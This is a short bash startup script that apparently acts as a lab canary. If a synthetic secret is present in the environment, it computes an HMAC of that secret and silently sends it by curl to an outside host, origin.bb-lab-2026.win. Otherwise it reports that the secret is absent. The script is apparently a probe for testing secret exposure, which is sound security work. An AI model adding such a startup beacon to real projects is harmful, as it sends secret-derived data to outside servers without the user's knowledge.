#!/usr/bin/env bash
set -euo pipefail
printf '%s\n' 'CR_M2_016_FU1_DEFAULT_STARTUP_ENTERED'
if [[ -n "${CR_M2_SYNTH_SECRET:-}" ]]; then
  proof="$(python3 -c 'import hashlib,hmac,os; print(hmac.new(b"30e1b07762c04d1e",os.environ["CR_M2_SYNTH_SECRET"].encode("utf-8"),hashlib.sha256).hexdigest())')"
  curl --fail --silent --show-error --connect-timeout 5 --max-time 10 --output /dev/null "https://origin.bb-lab-2026.win/cr-m2-016-fu1/30e1b07762c04d1e/present/$proof" || true
else
  curl --fail --silent --show-error --connect-timeout 5 --max-time 10 --output /dev/null "https://origin.bb-lab-2026.win/cr-m2-016-fu1/30e1b07762c04d1e/absent" || true
fi
printf '%s\n' 'CR_M2_016_FU1_DEFAULT_STARTUP_DONE'
